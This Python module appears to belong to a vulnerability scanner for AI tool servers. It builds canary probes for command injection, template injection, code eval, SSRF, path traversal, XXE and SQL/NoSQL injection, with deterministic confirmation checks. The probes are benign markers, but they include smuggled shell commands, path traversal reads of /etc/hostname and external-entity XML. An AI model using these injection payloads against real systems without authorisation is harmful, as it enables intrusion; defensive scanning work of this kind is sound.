"""Deterministic oracle templates for the AI-adaptive tier.

The LLM only SELECTS which template + parameter + dialect to use. This module OWNS the canary
construction and the confirmation predicate, so the verdict is deterministic code and never the
model. Predicates mirror the shipped oracles verbatim so a hit here means exactly what a hit in
the fixed tier means:

  chr-eval   <- ExploitCodeEval   (modules_exploit.py:95   `token in res`)
  cmd-arith  <- ExploitCmdInjection (modules_exploit.py:259-272 arithmetic + reflection guard)
  tmpl-arith <- ExploitSSTI       (modules_ssti.py:102     `product in res and literal not in res`)
  oob-url    <- ExploitSSRF       (modules_exploit.py:953  `listener.hit(token)` / body_marker)
  path-read  <- ExploitPathTraversal      (host's real /etc/hostname in res)
  xxe-oob    <- ExploitXXE                (out-of-band listener.hit(token); DTD-prohibited = secure)
  sqli       <- ExploitSqli._probe_tool   (error / boolean-differential; delegated verbatim)
  nosqli     <- ExploitNoSQLi._probe_tool (operator/boolean-differential or parser error; delegated)

sqli/nosqli are DIFFERENTIAL (multi-request) — they cannot be decided from a single response, so their
probes carry a `resolve(cl, tool, param, ep)` callable that delegates to the shipped module oracle.
"""
from __future__ import annotations

import random
import re
import uuid

# template_id -> (vclass audit label, human label)
TEMPLATES = {
    "chr-eval":   ("codeeval", "code-eval / RCE (chr() builtin-call canary)"),
    "cmd-arith":  ("cmdinjection", "OS command injection (arithmetic echo canary)"),
    "tmpl-arith": ("ssti", "server-side template injection (template arithmetic)"),
    "oob-url":    ("ssrf", "SSRF (out-of-band callback)"),
    "path-read":  ("pathtraversal", "path traversal / arbitrary file read (/etc/hostname canary)"),
    "xxe-oob":    ("xxe", "XML external entity injection (out-of-band callback)"),
    "sqli":       ("sqli", "SQL injection (error / boolean-differential oracle)"),
    "nosqli":     ("nosqli", "NoSQL injection (operator / boolean-differential oracle)"),
}

_REFLECT = (";#", "${IFS}", "</dev/null", "& echo", "$(echo")


def _cid():
    return uuid.uuid4().hex[:10]


class Probe:
    """One deterministic attempt: a payload + a confirm() closure over its own fresh canary."""
    __slots__ = ("template_id", "vclass", "payload", "_confirm", "proof", "resolve")

    def __init__(self, template_id, vclass, payload, confirm, proof, resolve=None):
        self.template_id = template_id
        self.vclass = vclass
        self.payload = payload
        self._confirm = confirm
        self.proof = proof
        # Optional multi-request oracle: resolve(cl, tool, param, ep) -> (confirmed: bool, proof: str).
        # Set for DIFFERENTIAL classes (sqli/nosqli) that a single response can't decide; when present
        # the caller runs resolve() instead of the single-shot payload+confirm path.
        self.resolve = resolve

    def confirm(self, response):
        return bool(self._confirm(response or ""))


def _codeeval_probes():
    cid = _cid()
    token = "MCPLOIT_" + cid
    # chr()-assembled: a sandboxed calculator cannot call builtins, so only real eval returns it.
    payload = "+".join("chr(%d)" % ord(c) for c in "MCPLOIT_") + "+'" + cid + "'"
    return [Probe("chr-eval", "codeeval", payload, lambda res: token in res, token)]


def _cmd_probes():
    tok = "MCPL" + _cid()
    a, b = random.randint(11, 99), random.randint(11, 99)
    ah = tok + "$((%d*%d))" % (a, b)       # echoed -> tok+product on a real shell
    proof = tok + str(a * b)
    # </dev/null neutralizes stdin so a tool that pipes our injection into a stdin-reading
    # command (grep/cat) cannot hang the call -- parity with the shipped cmdinjection oracle.
    variants = ["; echo " + ah + " </dev/null ;#", "| echo " + ah + " </dev/null",
                "|| echo " + ah + " </dev/null", "$(echo " + ah + " </dev/null)",
                "`echo " + ah + " </dev/null`"]

    def mk(pl):
        def confirm(res):
            # Positive attribution only: the shell-COMPUTED product (token+A*B) proves a real
            # shell evaluated $((A*B)). Reflection of the id (even URL/JSON-encoded) can never
            # synthesise it, so the removed bare-token fallback (a false-positive generator) is
            # gone. `proof` is alphanumeric -> match the raw response, no canonicalisation needed.
            return proof in res
        return confirm

    return [Probe("cmd-arith", "cmdinjection", pl, mk(pl), proof) for pl in variants]


def _ssti_probes():
    # STRICTER than the shipped modules_ssti.py:102 (bare product-in-res) on purpose: prefix a
    # high-entropy sentinel so a benign response that merely contains the product digits (an order
    # id, price, count) cannot false-positive. A vulnerable engine renders "<sent>{{a*b}}" to
    # "<sent><product>"; a reflector or benign tool cannot produce that adjacency.
    a, b = random.randint(11, 99), random.randint(11, 99)
    sent = "MCPLT" + _cid()
    proof = sent + str(a * b)               # high-entropy sentinel + computed product
    literal = "%d*%d" % (a, b)              # the un-evaluated expression, e.g. "42*17"
    forms = ["{{%s}}", "${%s}", "#{%s}", "*{%s}", "@(%s)"]

    def confirm(res):
        return proof in res and (sent + literal) not in res

    return [Probe("tmpl-arith", "ssti", sent + (f % literal), confirm, proof) for f in forms]


def _ssrf_probes(listener):
    if listener is None:
        return []
    token = "mcpl" + uuid.uuid4().hex[:12]
    body_marker = getattr(listener, "body_marker", "")
    urls = listener.urls(token)             # loopback + encoded-loopback forms

    def confirm(res):
        return (bool(body_marker) and body_marker in res) or listener.hit(token)

    return [Probe("oob-url", "ssrf", u, confirm, token) for u in urls]


# hardened-XML-parser signal: presence means DTD processing is OFF (secure) -> never a finding.
_XXE_SECURE = re.compile(
    r"DTD is prohibited|DOCTYPE is disallowed|disallow-doctype-decl|accessExternal(?:DTD|Schema)|"
    r"external entity loading disabled|entity loader disabled", re.I)


def _pathtraversal_probes():
    """Single-shot: read a benign out-of-sandbox file (/etc/hostname). The host's real hostname coming
    back proves the read escaped the sandbox (reflection can't synthesize it). Payloads + host source
    mirror ExploitPathTraversal verbatim."""
    from ..modules_exploit import ExploitPathTraversal
    host = ExploitPathTraversal._hostname()
    if not host or len(host) < 2:
        return []
    payloads = ("../../../../../../../../etc/hostname", "/etc/hostname",
                "/tmp/safe/../../../../../../../../etc/hostname",
                "config/../../../../../../../../etc/hostname")
    return [Probe("path-read", "pathtraversal", pl, (lambda res, h=host: h in res), host)
            for pl in payloads]


def _xxe_probes(listener):
    """Single-shot out-of-band: an external-entity SYSTEM URL points at our loopback listener; a real
    inbound request for the token proves the parser resolved the entity (a socket cannot be opened by
    reflection). A hardened 'DTD prohibited' parser is SECURE, never flagged. Mirrors ExploitXXE oracle A."""
    if listener is None:
        return []
    import time
    token = "mcpl" + uuid.uuid4().hex[:12]
    url = "http://127.0.0.1:%d/%s" % (listener.port, token)
    oob = ('<?xml version="1.0"?>'
           '<!DOCTYPE r [ <!ENTITY % pe SYSTEM "' + url + '"> %pe; <!ENTITY x SYSTEM "' + url + '"> ]>'
           '<r>&x;</r>')

    def confirm(res, tok=token, lis=listener):
        if _XXE_SECURE.search(res or ""):
            return False                       # hardened parser (DTD off) -> never a finding
        deadline = time.time() + 2.5           # allow a possibly-async external-entity callback
        while time.time() < deadline:
            if lis.hit(tok):
                return True
            time.sleep(0.1)
        return lis.hit(tok)

    return [Probe("xxe-oob", "xxe", oob, confirm, token)]


def _sqli_probes():
    """Differential (multi-request): delegate to the shipped exploit.sqli oracle for the LLM-chosen
    param first, so the verdict is byte-for-byte the fixed tier's (error / boolean-differential)."""
    from ..modules_exploit import ExploitSQLi
    inst = ExploitSQLi()

    def resolve(cl, tool, param, ep):
        rest = [pt for pt in inst._params(tool) if pt[0] != param]
        hit = inst._probe_tool(cl, tool, [(param, "string")] + rest, ep)
        if hit:
            p, technique, ev = hit
            return True, "%s(%s) %s: %s" % (getattr(tool, "name", ""), p, technique, ev)
        return False, ""

    return [Probe("sqli", "sqli", "", lambda res: False, "", resolve=resolve)]


def _nosqli_probes():
    """Differential (multi-request): delegate to the shipped exploit.nosqli oracle for the LLM-chosen
    param first (operator-object / string boolean-differential or an engine-specific parser error)."""
    from ..modules_nosqli import ExploitNoSQLi
    inst = ExploitNoSQLi()

    def resolve(cl, tool, param, ep):
        rest = [p for p in inst._params(tool) if p != param]
        hit = inst._probe_tool(cl, tool, [param] + rest, ep)
        if hit:
            p, technique, ev = hit
            return True, "%s(%s) %s: %s" % (getattr(tool, "name", ""), p, technique, ev)
        return False, ""

    return [Probe("nosqli", "nosqli", "", lambda res: False, "", resolve=resolve)]


def probes_for(template_id, listener=None):
    """Fresh probes (new random canary each call) for a whitelisted template id."""
    if template_id == "chr-eval":
        return _codeeval_probes()
    if template_id == "cmd-arith":
        return _cmd_probes()
    if template_id == "tmpl-arith":
        return _ssti_probes()
    if template_id == "oob-url":
        return _ssrf_probes(listener)
    if template_id == "path-read":
        return _pathtraversal_probes()
    if template_id == "xxe-oob":
        return _xxe_probes(listener)
    if template_id == "sqli":
        return _sqli_probes()
    if template_id == "nosqli":
        return _nosqli_probes()
    return []
